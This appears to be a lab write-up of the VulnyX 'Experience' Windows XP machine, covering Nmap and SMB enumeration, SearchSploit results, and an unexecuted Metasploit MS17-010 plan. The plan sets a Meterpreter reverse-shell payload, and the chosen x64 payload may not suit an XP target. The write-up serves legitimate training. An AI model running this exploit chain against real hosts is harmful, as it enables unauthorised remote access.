---
title: "VulnyX: Experience"
date: 2026-12-11
draft: false
summary: "Reconnaissance and vulnerability research on a Windows XP host on VulnyX: SMB enumeration, a review of known MS17-010 exploits, and a planned attack path that has not yet been confirmed."
ShowToc: true
TocOpen: false
cover:
  image: "image.png"
  alt: "VulnyX Experience machine"
  relative: true
---

## Machine Information

| Field       | Value                                   |
|-------------|------------------------------------------|
| Platform    | [VulnyX](https://vulnyx.com/)            |
| Machine     | Experience                                |
| OS          | Windows XP (per Nmap)                     |
| IP Address  | 192.168.100.198                          |
| Difficulty  | Low                                       |
| Status      | Enumeration and vulnerability research documented; exploitation outcome not yet confirmed |

## Summary

Experience is a Windows XP host exposing only RPC, NetBIOS and SMB. Nmap flagged the target as a legacy, unpatched Windows build with SMB message signing disabled — conditions consistent with exposure to MS17-010 ("EternalBlue"/"EternalRomance"). An anonymous SMB enumeration attempt failed outright, and a review of known SMB exploits via SearchSploit confirmed MS17-010 as the most promising path, with Metasploit's `exploit/windows/smb/ms17_010_psexec` module identified as a likely fit. That exploitation attempt has not yet been carried out and verified, so this writeup stops at the planned attack path rather than claiming a confirmed foothold.

![VulnyX Experience machine](image.png)

## Reconnaissance

An `nmap` service and version scan (`-sCV`) was run against the target.

```text
# Nmap 7.991 scan initiated Fri Dec 11 18:20:41 2026 as: /usr/lib/nmap/nmap --privileged -sCV -oN experience.scan 192.168.100.198
Nmap scan report for 192.168.100.198
Host is up (0.00082s latency).
Not shown: 997 closed tcp ports (reset)
PORT    STATE SERVICE      VERSION
135/tcp open  msrpc        Microsoft Windows RPC
139/tcp open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds Windows XP microsoft-ds
MAC Address: 08:00:27:4D:4F:BD (Oracle VirtualBox virtual NIC)
Service Info: OSs: Windows, Windows XP; CPE: cpe:/o:microsoft:windows, cpe:/o:microsoft:windows_xp

Host script results:
| smb-os-discovery:
|   OS: Windows XP (Windows 2000 LAN Manager)
|   OS CPE: cpe:/o:microsoft:windows_xp::-
|   Computer name: experience
|   NetBIOS computer name: EXPERIENCE\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2026-12-12T02:20:53-08:00
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
|_clock-skew: mean: 15h00m03s, deviation: 5h39m24s, median: 11h00m03s
|_nbstat: NetBIOS name: EXPERIENCE, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:4d:4f:bd (Oracle VirtualBox virtual NIC)
|_smb2-time: Protocol negotiation failed (SMB2)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Dec 11 18:20:59 2026 -- 1 IP address (1 host up) scanned in 18.59 seconds
```

### Open Ports

- 135/tcp — Microsoft RPC
- 139/tcp — NetBIOS Session Service
- 445/tcp — SMB

Nmap identified the host as Windows XP and reported SMB message signing as disabled. SMB2 protocol negotiation failed outright — on its own, neither observation confirms an exploitable vulnerability, but together with the OS fingerprint they point toward a legacy SMB1 stack.

## Enumeration

An anonymous SMB share listing was attempted:

```text
$ smbclient -NL //192.168.100.198/
session setup failed: NT_STATUS_INVALID_PARAMETER
```

The session setup failed outright, so this attempt did not establish whether any shares were present. Given the legacy target, SMB protocol compatibility between the attacking machine's `smbclient` and the target's SMB1-only stack is one likely cause, and is worth revisiting with explicit protocol version flags.

## Vulnerability Research

SearchSploit was used to review known SMB vulnerabilities:

```text
$ searchsploit smb
------------------------------------------------------------------------------ ---------------------------------
 Exploit Title                                                                |  Path
------------------------------------------------------------------------------ ---------------------------------
Microsoft Windows - 'EternalRomance'/'EternalSynergy'/'EternalChampion' SMB R | windows/remote/43970.rb
Microsoft Windows - SMB Relay Code Execution (MS08-068) (Metasploit)          | windows/remote/16360.rb
Microsoft Windows - SMB Remote Code Execution (RCE) Scanner (MS17-010) (Metas | windows/dos/41891.rb
Microsoft Windows 7/2008 R2 - 'EternalBlue' SMB Remote Code Execution (RCE) ( | windows/remote/42031.py
Microsoft Windows 2000/XP - SMB Authentication Remote Overflow                | windows/remote/20.txt
Microsoft Windows XP/2000 - 'Mrxsmb.sys' Local Privilege Escalation (LPE) (MS | windows/local/1911.c
...
------------------------------------------------------------------------------ ---------------------------------
```

Given the confirmed Windows XP fingerprint and disabled message signing, **MS17-010** (the vulnerability class behind EternalBlue/EternalRomance/EternalChampion) stood out as the most relevant candidate. Within Metasploit, `exploit/windows/smb/ms17_010_psexec` was identified as the module most likely to fit this target.

## Planned Exploitation (Unconfirmed)

The intended attack path was to configure and run the identified module against the target:

```text
use exploit/windows/smb/ms17_010_psexec
set RHOSTS 192.168.100.198
set RPORT 445
set LHOST 192.168.100.101
set LPORT 4444
set PAYLOAD windows/x64/meterpreter/reverse_tcp
exploit
```

This step was not carried out with the results recorded, so this writeup does not claim a successful exploit, shell, privilege escalation, or flag capture. The actual module output, session details, and flag values will be added here once the exploitation is re-run and verified.

## Next Steps

- Confirm the target's exact Windows XP service pack and architecture (the `smb-os-discovery` output above is a reasonable starting point).
- Revisit the failed SMB enumeration attempt, including SMB1 client compatibility flags for `smbclient`.
- Confirm MS17-010 exposure directly (for example with the Metasploit auxiliary scanner) before committing to an exploit module.
- Re-run the exploitation attempt and document the exact module used, its output, the resulting access level, and the flags, once a foothold is actually confirmed.
